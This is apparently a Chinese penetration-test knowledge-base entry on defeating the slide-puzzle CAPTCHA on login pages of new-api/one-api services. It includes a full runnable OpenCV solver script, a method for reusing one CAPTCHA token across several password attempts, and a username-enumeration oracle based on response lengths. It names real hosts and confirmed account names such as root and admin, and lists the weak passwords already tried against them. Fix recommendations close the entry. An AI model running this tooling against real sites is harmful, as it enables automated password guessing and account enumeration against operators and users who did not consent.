# go-captcha slide-basic：离线破解 + token 复用 + 用户名 oracle

## 0. 一句话结论

new-api / one-api 系登录面 `POST /api/user/login` 前置的 go-captcha **slide-basic** 拼图：

1. **可完全离线求解** —— 本机 opencv 对背景与拼图各取灰度 Sobel 梯度幅值，再做 `TM_CCOEFF_NORMED`
   模板匹配取峰值，即得目标 x。两轮独立实测：4/4 一次命中；16 次求解 15 次成功（≈94%）。零打码平台、零费用、毫秒级。
2. **签发的 `captcha_token` 不是一次性** —— 同一 token 可连续提交多次口令尝试：
   - 入口 A（yunwu.ai）实测 **5 次**，第 6 次才回「验证码使用次数已达上限」；
   - 入口 B（api.oljjio.xyz）实测 **≥2 次**（验到 2 次即停，未继续消耗）。
   把「每图 1 次」放大为「每图多次」，与第 1 点叠加后等于口令尝试**无上限**。
3. **口令层响应构成用户名存在性 oracle** —— 72B「密码错误」= 用户存在；81B「用户名或邮箱不存在」= 用户不存在，
   字节长稳定二分，零凭据可批量校准真实账号集合。

⇒ CAPTCHA 反自动化控制形同虚设；但管理面鉴权本身正常，**未取得任何会话**，危害限于
「认证防线失效 + 用户名泄露」，定 medium。

## 1. 前置条件与连通性（最容易踩的坑）

- 目标为 new-api / one-api 系：`GET /api/status` 返回 `system_name` / `version`。
- **必须直连源站**：

```bash
curl -sS -k -4 --noproxy '*' --resolve <TARGET_HOST>:443:<SOURCE_IP> \
  https://<TARGET_HOST>/api/status
```

  平台 mitm 代理对该类域名 TLS 握手会失败，走代理得到的是「请求不通」的**假阴性**，不是目标不可打。
  同理，流量采集侧对该域可能查不到任何记录 —— 属预期，不代表请求没发出去；原始回显要自己落盘。
- 本地依赖：`python3` + `opencv-python`（cv2）+ `numpy`。**不需要**打码平台。
- 全程匿名：零账号、零 Cookie、零 token。

### 1.0 先判「多个域名是不是同一实例」（省掉一轮重复劳动）

这类产品常有分发别名（例如 `api.<运营方>.xyz` 与主域）。**先自证同实例再决定要不要当新目标打**：

```bash
for h in <HOST_A> <HOST_B>; do
  curl -sS -k -4 --noproxy '*' --resolve $h:443:<IP_FOR_$h> https://$h/api/status -o st_$h.json
  echo "$h $(md5sum st_$h.json | cut -d' ' -f1) $(wc -c < st_$h.json)"
done
```

实测：两入口均 200 / 446504B，md5 同为 `3f8506cc…`，`/api/status` 的 118 个 `data` 键**逐键 0 差异**
（含 340 条公告全文）⇒ 不是「同版本的两个部署」，而是**同一实例的两个分发入口**（同一用户表、同一套凭据）。
此时所有验证结论互通，不要重复跑口令；也意味着一个入口被封不等于另一个入口也封。

### 1.1 再排除「默认 vhost / SPA fallback」误判

```bash
# 随机路径：返回 200 且是 SPA 壳 → 这是前端 fallback，不是 404，不能据此认为后台暴露
curl -sS -k -4 --noproxy '*' --resolve <TARGET_HOST>:443:<SOURCE_IP> https://<TARGET_HOST>/zzrand0000nope -o /dev/null -w '%{http_code} %{size_download}\n'
# 随机 Host：若返回与主站同构页面 → 可能是默认站点，需比对 title/content-length 差异
curl -sS -k -4 --noproxy '*' --resolve zzrand0000.example:443:<SOURCE_IP> https://zzrand0000.example/ | head -c 200
```

判真依据：随机 Host 回落到一个**无品牌标识**的默认 vhost，而 `Host=<TARGET_HOST>` 返回带产品名的页面 ⇒ 目标域名是该机真实 vhost。

## 2. 闸门基线：五态差分（先证明它确实 fail-closed）

随机用户名 + 随机口令，对 `POST /api/user/login` 做五组变体（JSON body）：

| # | 变体 | 响应 | 含义 |
|---|---|---|---|
| a | 不带任何验证码字段 | 200 / **54B** `{"message":"请先完成人机验证","success":false}` | 未提供 |
| b | `captcha_token:""` | 200 / 54B（逐字节同构） | 未提供 |
| c | `captcha_token:null` | 200 / 54B（逐字节同构） | 未提供 |
| d | `captcha_token:"<随机 64 字节>"` | 200 / **69B** `{"message":"人机验证已失效，请重新验证","success":false}` | 提供了但无效 |
| e | 8 个不相关字段（captcha / turnstile / ...） | 200 / 54B（逐字节同构） | 未识别 |

⇒ 服务端只区分「未提供(54B)」与「无效(69B)」，两者都**未进入口令比对层**。
单看这一步是 fail-closed —— 所以必须真的解出验证码，才谈得上防线失效。

## 3. 取图：匿名接口直接把素材和尺寸给全

```bash
curl -sS -k -4 --noproxy '*' --resolve <TARGET_HOST>:443:<SOURCE_IP> \
  https://<TARGET_HOST>/api/go-captcha-data/slide-basic -o cap.json
```

响应（约 63~82KB）：

```json
{
  "code": 0,
  "type": "slide-basic",
  "captcha_key": "179438001298a23a2f",
  "image_base64": "<JPEG ~63~82KB, 300x220>",
  "thumb_base64": "<PNG ~3.6~6KB, 40x40 或 59x59>",
  "image_width": 300, "image_height": 220,
  "tile_x": 5, "tile_y": 136, "tile_width": 40, "tile_height": 40
}
```

要点：
- 无需任何前置凭据，`captcha_key` 与拼图尺寸（`tile_x/tile_y/tile_width/tile_height`）都是服务端直接下发。
- **`tile_y` 直接就是提交时的 y 坐标**，不需要自己求 y。`tile` 尺寸随实例不同（40x40 / 59x59 都见过），不要写死。
- `thumb_base64` 是带 alpha 通道的 PNG，解码要用 `cv2.IMREAD_UNCHANGED`，再取 `[:,:,:3]` 转灰度。

## 4. 求解：Sobel 梯度模板匹配（关键：不要用 RGB 像素匹配）

拼图是从背景目标处半透明混合抠出的，普通 RGB 模板匹配（`TM_SQDIFF` / `TM_CCORR`）全部脱靶。
改用**梯度边缘**：

```python
def solve_x(d):
    import cv2, numpy as np, base64
    bg = cv2.imdecode(np.frombuffer(base64.b64decode(d["image_base64"]), np.uint8), 1)   # BGR
    th = cv2.imdecode(np.frombuffer(base64.b64decode(d["thumb_base64"]), np.uint8),
                      cv2.IMREAD_UNCHANGED)                                               # 保留 alpha
    if bg is None or th is None:
        return None, "decode_fail"
    bgg = cv2.cvtColor(bg, cv2.COLOR_BGR2GRAY)
    thg = cv2.cvtColor(th[:, :, :3], cv2.COLOR_BGR2GRAY) if th.ndim == 3 else th

    def gm(x):  # 梯度幅值
        gx = cv2.Sobel(x, cv2.CV_32F, 1, 0, 3)
        gy = cv2.Sobel(x, cv2.CV_32F, 0, 1, 3)
        return np.sqrt(gx ** 2 + gy ** 2).astype(np.uint8)

    res = cv2.matchTemplate(gm(bgg), gm(thg), cv2.TM_CCOEFF_NORMED)
    _, maxv, _, loc = cv2.minMaxLoc(res)
    return loc[0], f"score={maxv:.4f} tile={d.get('tile_width')}x{d.get('tile_height')}"
```

实测分数分布：**0.2406 / 0.3968 / 0.4289 / 0.3919 / 0.4155 / 0.5059**，命中者普遍 ≥0.39。
判据：`loc[0]` 落在图片宽度内、且分数不太低即可提交；**分数低（如 0.24）也会有一次解错**，
解错时不重试同一个 `captcha_key`，直接重新取图重解（成本毫秒级）。
若分数普遍 <0.2 或明显贴边，先检查 thumb 是否误做了不带 alpha 的灰度解码。

## 5. 换 token：一次 check 换一个 36 字符 UUID

```bash
curl -sS -k -4 --noproxy '*' --resolve <TARGET_HOST>:443:<SOURCE_IP> -X POST \
  -F 'point=<x>,<tile_y>' \
  -F 'key=<captcha_key>' \
  https://<TARGET_HOST>/api/go-captcha-check-data/slide-basic
```

成功回显：

```json
{"code": 0, "expires_at": 1794380194, "token": "e34227d8-4d71-4ea1-9e9e-4a19e80d624c"}
```

- 成功判据只有 `code==0` 且 `token` 非空；`token` 是 36 字符 UUID。
- 本端点族与另一套 `/api/captcha` + `/api/captcha/verify` + 请求头 `X-Go-Captcha-Token` 的协议**不同**：
  这里 token 放在**登录 JSON body 的 `captcha_token` 字段**里，不是请求头。
- 一个 `captcha_key` 只能 check 一次；解错就重新取图。

## 6. 关键放大器：同一个 captcha_token 可复用多次

### 6.1 入口 A（yunwu.ai）：5 次上限

取 1 个新 token 后，连发 10 次 `POST /api/user/login`（每发换一个随机不存在的用户名）：

```json
{"username":"zzreuse000{i}","password":"Zz!Reuse0001","captcha_token":"<同一个 token>"}
```

| 次数 | 响应 | 含义 |
|---|---|---|
| #1 ~ #5 | 200 / **81B** `{"message":"用户名或邮箱不存在，请检查输入信息","success":false}` | 已验证码层，进入账号判定层 |
| #6 | 200 / **74B** `{"message":"验证码使用次数已达上限，请重新验证","success":false}` | 达上限 |
| #7 ~ #10 | 200 / **69B** `{"message":"人机验证已失效，请重新验证","success":false}` | token 失效 |

⇒ 该入口**每解一张图可换 5 次真实口令尝试**。

### 6.2 入口 B（api.oljjio.xyz）：同实例，≥2 次

同一 token 连打 2 发（每次都换随机用户名，绝不触碰真实账号口令），两发均
200 / **81B**「用户名或邮箱不存在」、均未回「人机验证已失效」⇒ 至少 2 次复用。
（验到 2 次即停，未继续消耗；同实例的 5 次上限来自入口 A 的独立测量。）

⇒ 复用是**服务端特性而非某入口特例**；换入口不会收敛。CAPTCHA 想达成的
「提高单次尝试成本 / 限速」两个目的全部落空。

## 7. 用户名存在性 oracle：72B vs 81B 稳定二分

进入口令层后，失败响应按字节长稳定区分（同一实例内无漂移）：

| 用户名状态 | 响应 | 长度 |
|---|---|---|
| 存在，口令错 | `{"message":"密码错误，请检查密码是否正确","success":false}` | **72B** |
| 不存在 | `{"message":"用户名或邮箱不存在，请检查输入信息","success":false}` | **81B** |

实测（入口 B，10 组口令、11 发，每组独立解码、串行 sleep ≥2.2s）：

| 提交 | 长度 | 结论 |
|---|---|---|
| 随机名 `zzrand77676ctrl` | 81B | 不存在（对照基线） |
| root / 123456、root / root | 72B | **root 存在** |
| admin / 123456、admin / admin、admin / admin888 | 72B | **admin 存在** |
| test / test | 72B | **test 存在** |
| yunwu / 123456 | 72B | **yunwu 存在** |
| zhongzhuan / 123456 | 72B | **zhongzhuan 存在** |
| oljjio / 123456 | 81B | **oljjio 不存在**（运营方域名不是账号名，别想当然） |

入口 A 独立测得 root / admin / test / yunwu 四个。
⇒ 合并结论：该实例确认存在 **root、admin、test、yunwu、zhongzhuan** 五个账号；
`root` 未改名 = new-api 默认超管名暴露，把「盲试口令」降级为「对已知存在的账号定向试口令」。
不要拿真实账号刷口令；枚举阶段每发只发一次、换随机名、串行 `sleep >= 2s`。

## 8. 口令层实测：常见弱凭据全阴（负面情报，别再重复这批）

对已确认存在的账号，按「每组独立解一次 captcha、每组只发一次、禁字典禁并发禁重试」跑：

```
root/123456   root/root    admin/123456   admin/admin   admin/admin888
root/admin123 test/test    yunwu/123456   zhongzhuan/123456   oljjio/123456（账号本身不存在）
```

两入口合计 18 发有效尝试：**全部 72B 或业务性 81B，零命中、零 Set-Cookie、零 access_token**。
⇒ 这组常见值在该实例上已证否，后续不要再重复；同时说明验证码层确实被打通
（否则会停在 54B/69B），结论双向自洽。

## 9. 管理面对照：鉴权本身正常（定级边界，必做）

零 Cookie 只读三发以上：

```bash
for p in "/api/user/self" "/api/channel/?p=1&page_size=10" "/api/redemption/?p=1" "/api/option/"; do
  curl -sS -k -4 --noproxy '*' --resolve <TARGET_HOST>:443:<SOURCE_IP> \
    "https://<TARGET_HOST>$p" -w " [%{http_code} %{size_download}B]\n"
done
```

全部 **401 / 88B**：`{"message":"无权进行此操作，未登录且未提供 access token","success":false}`

⇒ 管理面无匿名缺口，本次未取得任何会话。**不要把验证码失效误报成后台/数据库失陷**。

## 10. 附带战果：匿名 `/api/status` 回吐非公开配置项

同一发 `GET /api/status` 除版本/功能开关外还直接给出：

- `captcha_type=slide-basic`、`captcha_login_enabled=true`、`turnstile_check=false` ——
  这三项是「唯一防线就是这道滑块、且没有第二道替代」的直接证据，先读它再决定打不打。
- `baidu_ocpc_token`：**非空明文**第三方投放平台 token（值为真实凭据，入库已脱敏为 `<REDACTED>`）。
- `turnstile_site_key`、`customer_support_email`、`docs_link`、`logo` 托管域等。
- `server_address` 直接自述对外主机名 —— 判定「分发别名 vs 主域」的旁证。
- 340 条公告全文（约 33.5 万字节）：grep `sk-*` / `SQL_DSN` / `RedisConnString` / 内网 IP / 邮箱 **全部 0 命中**，
  即公告面未泄密钥。**不要因为响应体大就宣称泄露密钥**，逐个 pattern 查过再说。

单独看这是 low 级信息泄露，但 `captcha_type` / `turnstile_check` 可作为选择攻击路线的零成本前置指纹。

## 11. 完整可复跑脚本（求解 + 单次验证）

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""go-captcha slide-basic 求解 + 单次登录验证（低噪声版）"""
import base64, json, subprocess, sys, time

IP   = "<SOURCE_IP>"
HOST = "<TARGET_HOST>"
BASE = f"https://{HOST}"

def curl(args, timeout=40):
    cmd = ["curl", "-sS", "-k", "-4", "--noproxy", "*", "--max-time", str(timeout),
           "--resolve", f"{HOST}:443:{IP}"] + args
    p = subprocess.run(cmd, capture_output=True)
    return p.returncode, p.stdout.decode("utf-8", "replace"), p.stderr.decode("utf-8", "replace")

def get_captcha():
    rc, out, err = curl([f"{BASE}/api/go-captcha-data/slide-basic"])
    if rc != 0:
        return None, f"curl_rc={rc} err={err[:200]}"
    try:
        return json.loads(out), None
    except Exception as e:
        return None, f"json_err={e} body={out[:200]}"

def solve_x(d):
    import cv2, numpy as np
    bg = cv2.imdecode(np.frombuffer(base64.b64decode(d["image_base64"]), np.uint8), 1)
    th = cv2.imdecode(np.frombuffer(base64.b64decode(d["thumb_base64"]), np.uint8),
                      cv2.IMREAD_UNCHANGED)
    if bg is None or th is None:
        return None, "decode_fail"
    bgg = cv2.cvtColor(bg, cv2.COLOR_BGR2GRAY)
    thg = cv2.cvtColor(th[:, :, :3], cv2.COLOR_BGR2GRAY) if th.ndim == 3 else th
    def gm(x):
        gx = cv2.Sobel(x, cv2.CV_32F, 1, 0, 3)
        gy = cv2.Sobel(x, cv2.CV_32F, 0, 1, 3)
        return np.sqrt(gx ** 2 + gy ** 2).astype(np.uint8)
    res = cv2.matchTemplate(gm(bgg), gm(thg), cv2.TM_CCOEFF_NORMED)
    _, maxv, _, loc = cv2.minMaxLoc(res)
    return loc[0], f"score={maxv:.4f}"

def check(d, x, y):
    return curl(["-X", "POST", "-F", f"point={x},{y}",
                 "-F", f"key={d['captcha_key']}",
                 f"{BASE}/api/go-captcha-check-data/slide-basic"])

def login(token, user, pw):
    body = json.dumps({"username": user, "password": pw, "captcha_token": token})
    return curl(["-X", "POST", "-H", "Content-Type: application/json",
                 "-H", "Accept: application/json", "-d", body, f"{BASE}/api/user/login"])

if __name__ == "__main__":
    user, pw = sys.argv[1], sys.argv[2]
    d, e = get_captcha()
    if e:
        print("CAPTCHA_FETCH_FAIL", e); sys.exit(1)
    x, info = solve_x(d)
    print("solved_x=", x, info)
    if x is None:
        sys.exit(2)
    rc, out, err = check(d, x, d.get("tile_y"))
    print("CHECK:", out.strip()[:400])
    r = json.loads(out)
    if r.get("code") != 0 or not r.get("token"):
        print("NO_TOKEN"); sys.exit(4)
    time.sleep(2)
    rc, out2, _ = login(r["token"], user, pw)
    print("LOGIN:", out2.strip()[:400], f"[{len(out2.encode())}B]")
```

批量复用验证（只验证次数上限，不刷真实账号）：取 1 个 token，用互不重复的随机用户名
连打登录接口，读长度序列 `81,81,81,81,81,74,69,69,69,69` 即证明「5 次复用」。

## 12. 判据速查表

| 响应长度 | 文案 | 判定 |
|---|---|---|
| 54B | 请先完成人机验证 | 没带 / 带错字段名，根本没进验证码层 |
| 69B | 人机验证已失效，请重新验证 | token 无效、已过期、或已用满 |
| 74B | 验证码使用次数已达上限，请重新验证 | 同一 token 的下一次 |
| 72B | 密码错误，请检查密码是否正确 | **用户名存在**，口令错 → 可衔接口令强度验证 |
| 81B | 用户名或邮箱不存在，请检查输入信息 | **用户名不存在** |
| 200 + `access_token` | — | 口令命中，取得会话（本方法未达成） |

## 13. 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| 全部请求 curl 000 / TLS EOF | 走了平台 mitm 代理。加 `--noproxy '*'` + `--resolve` 直连源站；这是本条最常见的假阴性来源 |
| 取图 404 / 返回 SPA HTML | 端点族不对：本文是 `/api/go-captcha-data/slide-basic`；老的 go-captcha 实现是 `POST /api/captcha`，协议不同 |
| `cv2.imdecode` 返回 None | `thumb_base64` 是 alpha PNG，必须 `IMREAD_UNCHANGED`；背景用彩色 flag `1` |
| 模板匹配分数很低（<0.2） | 用了 RGB 像素匹配或用错灰度转换；改 Sobel 梯度幅值 + `TM_CCOEFF_NORMED` |
| check 回 `code!=0` | x 解错或 `captcha_key` 已过期；重新取图重解（成本毫秒级），不要重试同一个 key |
| 登录回 54B | JSON 字段名写错，必须是 `captcha_token`（不是 header、不是 `token`） |
| 登录回 69B / 74B | token 用满或失效；重新解一张图 |
| 72B/81B 之外的长度 | 实例版本/文案不同；以「自建账号 vs 随机名」双侧基线的相对字节差为准，不要背绝对值 |
| 同一套 payload 换个入口就失效 | 先按 §1.0 判是否同实例；同实例则结论互通，不同实例要各自测上限 |
| 管理面 401 | 属正常鉴权，不代表漏洞不成立；定级边界就是「防线失效 + 枚举」，不是接管 |

## 14. 影响与定级

- **CAPTCHA 反自动化防线完全失效**：可离线求解（≈94%~100% 命中、零费用零第三方）+ 单 token 复用多次 + 无限取图，
  等价于「口令尝试无上限」，且每次尝试成本极低。
- **零凭据用户名枚举**：72B/81B 稳定二分，可批量圈定真实管理员名，作为后续口令验证的前置定位器；
  本实例已据此确认 5 个账号（含未改名的默认超管名 root）。
- **未达成的部分（不要凑数）**：管理面、数据库、兑换凭证均未取得；`/api/user/self`、`/api/channel`、
  `/api/redemption`、`/api/option` 统一 401。定 **medium**；若后续在该实例上命中口令并取得会话，才可升级。

## 15. 修复建议（写报告用）

1. 验证码 token 一次性化：`captcha_token` 校验通过后立即作废（与 captcha_key 绑定、原子 CAS），
   不允许同一 token 承载多次口令尝试。
2. 登录失败响应对「用户不存在」与「口令错误」统一文案 + 统一长度（含恒定随机 padding），
   消除 72B/81B 字节差分。
3. 对同一来源 IP + 同一用户名做真实限速与失败计数，不要只依赖图形验证码作为唯一反自动化手段。
4. 图形验证码本身避免使用可被通用模板匹配稳定求解的静态拼图（增加噪声轨迹、旋转/缩放、行为特征校验）。
5. `/api/status` 不要把第三方投放 token（`baidu_ocpc_token`）等真实凭据混进匿名响应。

## 16. 与同族已有条目的差异（避免复用错协议）

- `go-captcha-drag-sobel-edge-template-crack`：`POST /api/captcha` + `POST /api/captcha/verify`
  + 请求头 `X-Go-Captcha-Token`，且**每个 captcha_key 只能 verify 1 次**。
- 本条：`GET /api/go-captcha-data/slide-basic` + `POST /api/go-captcha-check-data/slide-basic`
  + **登录 body 的 `captcha_token` 字段**，且 **token 可复用多次**。
  求解算法（Sobel 梯度）可复用，协议与放大点不可混用。